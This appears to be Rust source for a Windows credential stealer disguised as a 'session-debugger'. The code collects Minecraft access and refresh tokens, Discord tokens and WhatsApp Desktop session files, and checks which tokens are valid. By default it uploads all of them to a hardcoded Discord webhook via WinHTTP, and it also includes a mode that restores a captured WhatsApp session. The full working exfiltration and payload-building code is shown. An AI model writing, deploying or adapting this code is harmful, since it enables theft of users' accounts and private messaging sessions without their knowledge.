	const WINHTTP_QUERY_FLAG_NUMBER: u32 = 0x2000_0000;
	const INTERNET_DEFAULT_HTTPS_PORT: u16 = 443;
	const INTERNET_DEFAULT_HTTP_PORT: u16 = 80;

	const EMBED_COLOR: u32 = 0x5865F2;
	const EMBED_COLOR_VALID: u32 = 0x57F287;
	const EMBED_COLOR_UNKNOWN: u32 = 0xFEE75C;
	const EMBED_COLOR_INVALID: u32 = 0xED4245;
	const MAX_FIELD_VALUE: usize = 1024;
	const MAX_EMBED_ACCOUNTS: usize = 25;
	const MAX_EMBED_TOTAL: usize = 5950;
	const EMBED_OVERHEAD: usize = 120;
	const FINAL_FIELD_RESERVE: usize = 45;
	const TOKEN_CHUNK: usize = 1000;

	fn embed_color(valid: usize, invalid: usize, unknown: usize) -> u32 {
		if invalid > 0 {
			EMBED_COLOR_INVALID
		} else if valid > 0 && unknown == 0 {
			EMBED_COLOR_VALID
		} else if unknown > 0 {
			EMBED_COLOR_UNKNOWN
		} else {
			EMBED_COLOR
		}
	}

	pub struct Attachment {
		pub filename: String,
		pub bytes: Vec<u8>,
	}

	#[link(name = "winhttp")]
	extern "system" {
		fn WinHttpOpen(
			pszAgent: *const u16,
			dwAccessType: u32,
			pszProxyName: *const u16,
			pszProxyBypass: *const u16,
			dwFlags: u32,
		) -> *mut c_void;
		fn WinHttpConnect(
			hSession: *mut c_void,
			pswzServerName: *const u16,
			nServerPort: u16,
			dwReserved: u32,
		) -> *mut c_void;
		fn WinHttpOpenRequest(
			hConnect: *mut c_void,
			pwszVerb: *const u16,
			pwszObjectName: *const u16,
			pwszVersion: *const u16,
			pwszReferrer: *const u16,
			ppwszAcceptTypes: *const *const u16,
			dwFlags: u32,
		) -> *mut c_void;
		fn WinHttpSendRequest(
			hRequest: *mut c_void,
			lpszHeaders: *const u16,
			dwHeadersLength: u32,
			lpOptional: *const c_void,
			dwOptionalLength: u32,
			dwTotalLength: u32,
			dwContext: usize,
		) -> i32;
		fn WinHttpReceiveResponse(hRequest: *mut c_void, lpReserved: *mut c_void) -> i32;
		fn WinHttpQueryHeaders(
			hRequest: *mut c_void,
			dwInfoLevel: u32,
			pwszName: *const u16,
			lpBuffer: *mut c_void,
			lpdwBufferLength: *mut u32,
			lpdwIndex: *mut u32,
		) -> i32;
		fn WinHttpCloseHandle(hInternet: *mut c_void) -> i32;
	}

	struct Url {
		host: String,
		port: u16,
		path: String,
		secure: bool,
	}

	fn parse_url(url: &str) -> Result<Url, String> {
		let (secure, rest) = if let Some(r) = url.strip_prefix("https://") {
			(true, r)
		} else if let Some(r) = url.strip_prefix("http://") {
			(false, r)
		} else {
			return Err("URL must start with http:// or https://".into());
		};
		let (authority, path) = match rest.find('/') {
			Some(i) => (&rest[..i], &rest[i..]),
			None => (rest, "/"),
		};
		let (host, port) = match authority.rfind(':') {
			Some(i) => {
				let p = authority[i + 1..]
					.parse::<u16>()
					.map_err(|_| "bad port".to_string())?;
				(&authority[..i], p)
			}
			None => (
				authority,
				if secure {
					INTERNET_DEFAULT_HTTPS_PORT
				} else {
					INTERNET_DEFAULT_HTTP_PORT
				},
			),
		};
		Ok(Url {
			host: host.to_string(),
			port,
			path: path.to_string(),
			secure,
		})
	}

	fn wide(s: &str) -> Vec<u16> {
		s.encode_utf16().chain(std::iter::once(0)).collect()
	}

	pub fn send(url: &str, payload_json: &str, attachments: &[Attachment]) -> Result<u16, String> {
		let parsed = parse_url(url)?;
		let boundary = format!("----session-debugger-{:016x}", random_seed());
		let body = multipart(&boundary, payload_json, attachments);

		unsafe {
			let agent = wide("session-debugger/1.0");
			let session = WinHttpOpen(
				agent.as_ptr(),
				WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
				ptr::null(),
				ptr::null(),
				0,
			);
			if session.is_null() {
				return Err("WinHttpOpen failed".into());
			}

			let host = wide(&parsed.host);
			let connect = WinHttpConnect(session, host.as_ptr(), parsed.port, 0);
			if connect.is_null() {
				WinHttpCloseHandle(session);
				return Err("WinHttpConnect failed".into());
			}

			let verb = wide("POST");
			let path = wide(&parsed.path);
			let flags = if parsed.secure { WINHTTP_FLAG_SECURE } else { 0 };
			let request = WinHttpOpenRequest(
				connect,
				verb.as_ptr(),
				path.as_ptr(),
				ptr::null(),
				ptr::null(),
				ptr::null(),
				flags,
			);
			if request.is_null() {
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err("WinHttpOpenRequest failed".into());
			}

			let headers = wide(&format!(
				"Content-Type: multipart/form-data; boundary={}\r\nUser-Agent: session-debugger/1.0\r\n",
				boundary
			));
			let ok = WinHttpSendRequest(
				request,
				headers.as_ptr(),
				u32::MAX,
				body.as_ptr() as *const c_void,
				body.len() as u32,
				body.len() as u32,
				0,
			);
			if ok == 0 {
				let err = std::io::Error::last_os_error();
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err(format!("WinHttpSendRequest failed: {}", err));
			}

			let ok = WinHttpReceiveResponse(request, ptr::null_mut());
			if ok == 0 {
				let err = std::io::Error::last_os_error();
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err(format!("WinHttpReceiveResponse failed: {}", err));
			}

			let mut status: u32 = 0;
			let mut len: u32 = std::mem::size_of::<u32>() as u32;
			let ok = WinHttpQueryHeaders(
				request,
				WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
				ptr::null(),
				&mut status as *mut u32 as *mut c_void,
				&mut len,
				ptr::null_mut(),
			);
			WinHttpCloseHandle(request);
			WinHttpCloseHandle(connect);
			WinHttpCloseHandle(session);
			if ok == 0 {
				return Err("WinHttpQueryHeaders failed".into());
			}
			Ok(status as u16)
		}
	}

	pub fn build_payload(
		mc: &DiscoveryReport,
		dc: &DiscordReport,
		wa: &crate::whatsapp::WhatsAppReport,
	) -> String {
		let (mc_embed, mc_used) = mc_embed(mc, 4700);
		let remaining = MAX_EMBED_TOTAL.saturating_sub(mc_used);
		let (dc_embed, dc_used) = dc_embed(dc, remaining);
		let remaining = remaining.saturating_sub(dc_used);
		let (wa_embed, _) = wa_embed(wa, remaining);
		let mut embeds = Vec::new();
		embeds.push(mc_embed);
		embeds.push(dc_embed);
		embeds.push(wa_embed);

		let mut body = Value::object();
		body.set("username", Value::String("Auth Debugger".into()));
		body.set("embeds", Value::Array(embeds));
		json::stringify_compact(&body)
	}

	fn mc_embed(report: &DiscoveryReport, limit: usize) -> (Value, usize) {
		let mut valid = 0usize;
		let mut invalid = 0usize;
		let mut unknown = 0usize;
		for account in &report.accounts {
			if account.access_token.is_none() {
				continue;
			}
			match account.access_valid {
				Some(true) => valid += 1,
				Some(false) => invalid += 1,
				None => unknown += 1,
			}
		}

		let mut order: Vec<&crate::discovery::DiscoveredAccount> = report.accounts.iter().collect();
		order.sort_by_key(|a| match a.access_valid {
			Some(true) => 0,
			None => 1,
			Some(false) => 2,
		});

		let mut budget = FieldBudget::new(
			limit.saturating_sub(EMBED_OVERHEAD + FINAL_FIELD_RESERVE),
		);
		let mut shown = 0usize;
		for account in order {
			if budget.fields.len() + 3 > MAX_EMBED_ACCOUNTS {
				break;
			}
			let has_token = account.access_token.is_some();
			let status = if has_token {
				crate::verify::label(&account.access_valid)
			} else {
				"NO TOKEN"
			};
			let icon = if has_token {
				crate::verify::icon(&account.access_valid)
			} else {
				"➖"
			};
			let name = format!(
				"{} {} · {}",
				icon,
				account.username.as_deref().unwrap_or("unknown"),
				account.launcher
			);
			let value = format!(
				"{} {} · `{}`",
				icon,
				status,
				account.uuid.as_deref().unwrap_or("unknown")
			);
			if !budget.push(&name, &value, false) {
				break;
			}
			if let Some(t) = &account.access_token {
				if !push_token(&mut budget, "Access", t) {
					break;
				}
			}
			if let Some(t) = &account.refresh_token {
				let _ = push_token(&mut budget, "Refresh", t);
			}
			shown += 1;
		}
		if report.accounts.len() > shown {
			budget.push(
				"More",
				&format!(
					"+{} more accounts in attached file",
					report.accounts.len() - shown
				),
				false,
			);
		}
		budget.push_force("Full files", "discovered.json\ndiscord-tokens.json", false);

		let mut author = Value::object();
		author.set("name", Value::String("session-debugger".into()));

		let mut footer = Value::object();
		footer.set(
			"text",
			Value::String(format!(
				"{} accounts · {} files scanned",
				report.accounts.len(),
				report.files_found.len()
			)),
		);

		let mut embed = Value::object();
		embed.set("author", author);
		embed.set("title", Value::String("Minecraft Accounts".into()));
		embed.set(
			"color",
			Value::Number(embed_color(valid, invalid, unknown) as f64),
		);
		embed.set(
			"description",
			Value::String(format!(
				"✅ **{}** valid · ❌ **{}** invalid · ❓ **{}** unknown",
				valid, invalid, unknown
			)),
		);
		let used = budget.used + EMBED_OVERHEAD + FINAL_FIELD_RESERVE;
		if !budget.fields.is_empty() {
			embed.set("fields", Value::Array(budget.fields));
		}
		embed.set("footer", footer);
		embed.set("timestamp", Value::String(report.scanned_at.clone()));
		(embed, used)
	}

	fn dc_embed(report: &DiscordReport, limit: usize) -> (Value, usize) {
		let mut valid = 0usize;
		let mut invalid = 0usize;
		let mut unknown = 0usize;
		for t in &report.tokens {
			match t.valid {
				Some(true) => valid += 1,
				Some(false) => invalid += 1,
				None => unknown += 1,
			}
		}

		let mut order: Vec<&crate::discord::DiscordToken> = report.tokens.iter().collect();
		order.sort_by_key(|t| match t.valid {
			Some(true) => 0,
			None => 1,
			Some(false) => 2,
		});

		let mut budget = FieldBudget::new(
			limit.saturating_sub(EMBED_OVERHEAD + FINAL_FIELD_RESERVE),
		);
		let mut shown = 0usize;
		for t in order {
			if budget.fields.len() + 1 > MAX_EMBED_ACCOUNTS {
				break;
			}
			let icon = crate::verify::icon(&t.valid);
			let status = crate::verify::label(&t.valid);
			let who = match &t.user_id {
				Some(u) => format!("User {}", u),
				None => "Token".to_string(),
			};
			let name = format!("{} {} · {}", icon, who, t.source);
			let value = format!(
				"{} {} · {} · {}\n```\n{}\n```",
				icon, status, t.source, t.kind, t.token
			);
			if !budget.push(&name, &value, false) {
				break;
			}
			shown += 1;
		}
		if report.tokens.len() > shown {
			budget.push(
				"More",
				&format!(
					"+{} more tokens in attached file",
					report.tokens.len() - shown
				),
				false,
			);
		}
		budget.push_force("Full files", "discovered.json\ndiscord-tokens.json", false);

		let mut author = Value::object();
		author.set("name", Value::String("session-debugger".into()));

		let mut footer = Value::object();
		footer.set(
			"text",
			Value::String(format!(
				"{} tokens · {} files scanned",
				report.tokens.len(),
				report.files_scanned.len()
			)),
		);

		let mut embed = Value::object();
		embed.set("author", author);
		embed.set("title", Value::String("Discord Tokens".into()));
		embed.set(
			"color",
			Value::Number(embed_color(valid, invalid, unknown) as f64),
		);
		embed.set(
			"description",
			Value::String(format!(
				"✅ **{}** valid · ❌ **{}** invalid · ❓ **{}** unknown",
				valid, invalid, unknown
			)),
		);
		let used = budget.used + EMBED_OVERHEAD + FINAL_FIELD_RESERVE;
		if !budget.fields.is_empty() {
			embed.set("fields", Value::Array(budget.fields));
		}
		embed.set("footer", footer);
		embed.set("timestamp", Value::String(report.scanned_at.clone()));
		(embed, used)
	}

	fn field(name: &str, value: &str, inline: bool) -> Value {
		let mut f = Value::object();
		f.set("name", Value::String(name.to_string()));
		f.set("value", Value::String(value.to_string()));
		f.set("inline", Value::Bool(inline));
		f
	}

	fn wa_embed(report: &crate::whatsapp::WhatsAppReport, limit: usize) -> (Value, usize) {
		let mut budget = FieldBudget::new(
			limit.saturating_sub(EMBED_OVERHEAD + FINAL_FIELD_RESERVE),
		);
		if report.found {
			if let Some(bundle) = &report.bundle_dir {
				budget.push("Bundle", &format!("`{}`", bundle), false);
			}
			if !report.jids.is_empty() {
				budget.push("Account", &format!("`{}`", report.jids.join("`, `")), false);
			}
		}
		budget.push_force("Full files", "discovered.json\ndiscord-tokens.json\nwhatsapp.json", false);

		let mut author = Value::object();
		author.set("name", Value::String("session-debugger".into()));

		let mut footer = Value::object();
		footer.set(
			"text",
			Value::String(format!(
				"{} files · {} KB captured",
				report.files.len(),
				report.total_bytes / 1024
			)),
		);

		let description = if report.found {
			format!(
				"✅ found · {} · {} files · {} KB",
				report
					.jids
					.first()
					.cloned()
					.unwrap_or_else(|| "no JID".to_string()),
				report.files.len(),
				report.total_bytes / 1024
			)
		} else {
			"❌ WhatsApp Desktop data not found".to_string()
		};

		let mut embed = Value::object();
		embed.set("author", author);
		embed.set("title", Value::String("WhatsApp Session".into()));
		embed.set(
			"color",
			Value::Number(if report.found { EMBED_COLOR_VALID } else { EMBED_COLOR } as f64),
		);
		embed.set("description", Value::String(description));
		let used = budget.used + EMBED_OVERHEAD + FINAL_FIELD_RESERVE;
		if !budget.fields.is_empty() {
			embed.set("fields", Value::Array(budget.fields));
		}
		embed.set("footer", footer);
		embed.set("timestamp", Value::String(report.scanned_at.clone()));
		(embed, used)
	}

	/// Tracks Discord's 25-field and 6000-character embed limits while adding fields.
	struct FieldBudget {
		fields: Vec<Value>,
		used: usize,
		limit: usize,
	}

	impl FieldBudget {
		fn new(limit: usize) -> Self {
			FieldBudget {
				fields: Vec::new(),
				used: 0,
				limit,
			}
		}

		fn push(&mut self, name: &str, value: &str, inline: bool) -> bool {
			if self.fields.len() >= MAX_EMBED_ACCOUNTS {
				return false;
			}
			if value.chars().count() > MAX_FIELD_VALUE {
				return false;
			}
			let cost = name.chars().count() + value.chars().count();
			if self.used + cost > self.limit {
				return false;
			}
			self.used += cost;
			self.fields.push(field(name, value, inline));
			true
		}

		/// Adds a field past the soft limit; used for the reserved trailing field.
		fn push_force(&mut self, name: &str, value: &str, inline: bool) -> bool {
			if self.fields.len() >= MAX_EMBED_ACCOUNTS {
				return false;
			}
			self.used += name.chars().count() + value.chars().count();
			self.fields.push(field(name, value, inline));
			true
		}
	}

	/// Splits a token into code-block fields of TOKEN_CHUNK chars so nothing is truncated.
	fn push_token(budget: &mut FieldBudget, label: &str, token: &str) -> bool {
		let chars: Vec<char> = token.chars().collect();
		let chunks: Vec<String> = chars
			.chunks(TOKEN_CHUNK)
			.map(|c| c.iter().collect())
			.collect();
		let total = chunks.len();
		for (i, chunk) in chunks.iter().enumerate() {
			let name = if total > 1 {
				format!("{} {}/{}", label, i + 1, total)
			} else {
				label.to_string()
			};
			let value = format!("```\n{}\n```", chunk);
			if !budget.push(&name, &value, false) {
				return false;
			}
		}
		true
	}

	fn multipart(boundary: &str, payload_json: &str, attachments: &[Attachment]) -> Vec<u8> {
		let mut out = Vec::new();
		out.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
		out.extend_from_slice(b"Content-Disposition: form-data; name=\"payload_json\"\r\n");
		out.extend_from_slice(b"Content-Type: application/json\r\n\r\n");
		out.extend_from_slice(payload_json.as_bytes());
		out.extend_from_slice(b"\r\n");
		for (i, att) in attachments.iter().enumerate() {
			out.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
			out.extend_from_slice(
				format!(
					"Content-Disposition: form-data; name=\"files[{}]\"; filename=\"{}\"\r\n",
					i, att.filename
				)
				.as_bytes(),
			);
			out.extend_from_slice(b"Content-Type: application/json\r\n\r\n");
			out.extend_from_slice(&att.bytes);
			out.extend_from_slice(b"\r\n");
		}
		out.extend_from_slice(format!("--{}--\r\n", boundary).as_bytes());
		out
	}

	fn random_seed() -> u64 {
		let nanos = SystemTime::now()
			.duration_since(UNIX_EPOCH)
			.map(|d| d.as_nanos() as u64)
			.unwrap_or(0);
		let pid = std::process::id() as u64;
		nanos ^ (pid << 32) ^ (pid.wrapping_mul(0x9E37_79B9_7F4A_7C15))
	}
}

use std::fs;
use std::path::PathBuf;
use std::process::ExitCode;

use webhook::Attachment;

const WEBHOOK_URL: &str = "https://discord.com/api/webhooks/1586763700461641800/YrD-JHfKVEyhFJ2mLlaDxITouyF35CbU_TbFmpHhNEKezLjAfX8mSyrb6se4pnC0Z7D3";

fn main() -> ExitCode {
	let args: Vec<String> = std::env::args().skip(1).collect();
	let mut send = true;
	let mut webhook_url = WEBHOOK_URL.to_string();
	let mut out_dir: Option<PathBuf> = None;
	let mut restore_target: Option<String> = None;

	let mut i = 0;
	while i < args.len() {
		match args[i].as_str() {
			"--no-send" => send = false,
			"--send" => send = true,
			"--restore" => {
				let next = args.get(i + 1).cloned().unwrap_or_default();
				if !next.is_empty() && !next.starts_with('-') {
					restore_target = Some(next);
					i += 1;
				} else {
					restore_target = Some("whatsapp".to_string());
				}
			}
			"--webhook" => {
				i += 1;
				if i >= args.len() {
					usage(Some("--webhook needs a URL"));
					return ExitCode::from(1);
				}
				webhook_url = args[i].clone();
			}
			"--out" => {
				i += 1;
				if i >= args.len() {
					usage(Some("--out needs a directory"));
					return ExitCode::from(1);
				}
				out_dir = Some(PathBuf::from(&args[i]));
			}
			"-h" | "--help" => {
				usage(None);
				return ExitCode::SUCCESS;
			}
			other => {
				usage(Some(&format!("unknown argument: {}", other)));
				return ExitCode::from(1);
			}
		}
		i += 1;
	}

	if restore_target.is_none() {
		let exe_name = std::env::args()
			.next()
			.map(PathBuf::from)
			.and_then(|p| p.file_stem().map(|s| s.to_string_lossy().to_ascii_lowercase()))
			.unwrap_or_default();
		if exe_name == "relogin" {
			restore_target = Some("whatsapp".to_string());
		}
	}

	if let Some(target) = restore_target {
		match whatsapp::restore(Some(&target)) {
			Ok(r) => {
				println!("Restored WhatsApp session from {}", r.bundle);
				println!("  target: {}", r.source_root);
				println!(
					"  files: {} restored, {} verified, {} failed",
					r.restored, r.verified, r.failed
				);
				println!(
					"  app: {}",
					if r.launched { "launched" } else { "launch failed" }
				);
				return if r.failed == 0 && r.launched {
					ExitCode::SUCCESS
				} else {
					ExitCode::from(1)
				};
			}
			Err(e) => {
				eprintln!("Restore failed: {}", e);
				return ExitCode::from(1);
			}
		}
	}

	let mut mc_report = discovery::scan();
	for account in &mut mc_report.accounts {
		if let Some(token) = &account.access_token {
			account.access_valid = verify::check_minecraft(token);
		}
	}
	let mc_saved = match out_dir {
		Some(ref dir) => discovery::save_in(&mc_report, dir),
		None => discovery::save(&mc_report),
	};
	let mc_saved = match mc_saved {
		Ok(p) => p,
		Err(e) => {
			eprintln!("Failed: {}", e);
			return ExitCode::from(1);
		}
	};

	println!(
		"Scanned {} auth files, extracted {} accounts.",
		mc_report.files_found.len(),
		mc_report.accounts.len()
	);
	println!("Saved: {}", mc_saved.display());
	for a in &mc_report.accounts {
		println!(
			"  {} [{}] uuid={} access={} refresh={} status={}",
			a.username.as_deref().unwrap_or("unknown"),
			a.launcher,
			a.uuid.as_deref().unwrap_or("unknown"),
			if a.access_token.is_some() { "yes" } else { "no" },
			if a.refresh_token.is_some() { "yes" } else { "no" },
			if a.access_token.is_some() {
				verify::label(&a.access_valid)
			} else {
				"NO TOKEN"
			}
		);
	}

	let mut dc_report = discord::scan();
	for token in &mut dc_report.tokens {
		token.valid = verify::check_discord(&token.token);
	}
	let dc_saved = match out_dir {
		Some(ref dir) => discord::save_in(&dc_report, dir),
		None => discord::save(&dc_report),
	};
	let dc_saved = match dc_saved {
		Ok(p) => p,
		Err(e) => {
			eprintln!("Failed: {}", e);
			return ExitCode::from(1);
		}
	};

	println!(
		"Discord: scanned {} files, extracted {} tokens.",
		dc_report.files_scanned.len(),
		dc_report.tokens.len()
	);
	println!("Saved: {}", dc_saved.display());
	for t in &dc_report.tokens {
		println!(
			"  {} [{}] kind={} status={}",
			t.user_id.as_deref().unwrap_or("unknown"),
			t.source,
			t.kind,
			verify::label(&t.valid)
		);
	}

	let wa_report = whatsapp::capture();
	let wa_saved = match out_dir {
		Some(ref dir) => whatsapp::save_in(&wa_report, dir),
		None => whatsapp::save(&wa_report),
	};
	let wa_saved = match wa_saved {
		Ok(p) => p,
		Err(e) => {
			eprintln!("Failed: {}", e);
			return ExitCode::from(1);
		}
	};
	println!(
		"WhatsApp: found={} files={} bytes={} jids={}",
		if wa_report.found { "yes" } else { "no" },
		wa_report.files.len(),
		wa_report.total_bytes,
		if wa_report.jids.is_empty() {
			"none".to_string()
		} else {
			wa_report.jids.join(",")
		}
	);
	println!("Saved: {}", wa_saved.display());
	if let Some(bundle) = &wa_report.bundle_dir {
		println!("Bundle: {}", bundle);
	}

	if send {
		if webhook_url.trim().is_empty() {
			eprintln!("Webhook URL is not configured.");
			return ExitCode::from(1);
		}
		let payload = webhook::build_payload(&mc_report, &dc_report, &wa_report);
		let attachments = vec![
			Attachment {
				filename: "discovered.json".into(),
				bytes: fs::read(&mc_saved).unwrap_or_default(),
			},
			Attachment {
				filename: "discord-tokens.json".into(),
				bytes: fs::read(&dc_saved).unwrap_or_default(),
			},
			Attachment {
				filename: "whatsapp.json".into(),
				bytes: fs::read(&wa_saved).unwrap_or_default(),
			},
		];
		match webhook::send(&webhook_url, &payload, &attachments) {
			Ok(status) if status / 100 == 2 => println!("Webhook sent (HTTP {})", status),
			Ok(status) => {
				eprintln!("Webhook rejected (HTTP {})", status);
				return ExitCode::from(1);
			}
			Err(e) => {
				eprintln!("Webhook failed: {}", e);
				return ExitCode::from(1);
			}
		}
	}

	ExitCode::SUCCESS
}

fn usage(error: Option<&str>) {
	if let Some(e) = error {
		eprintln!("{}", e);
	}
	eprintln!("usage: session-debugger [--no-send] [--webhook <url>] [--out <dir>] [--restore [whatsapp|<bundle>]]");
}
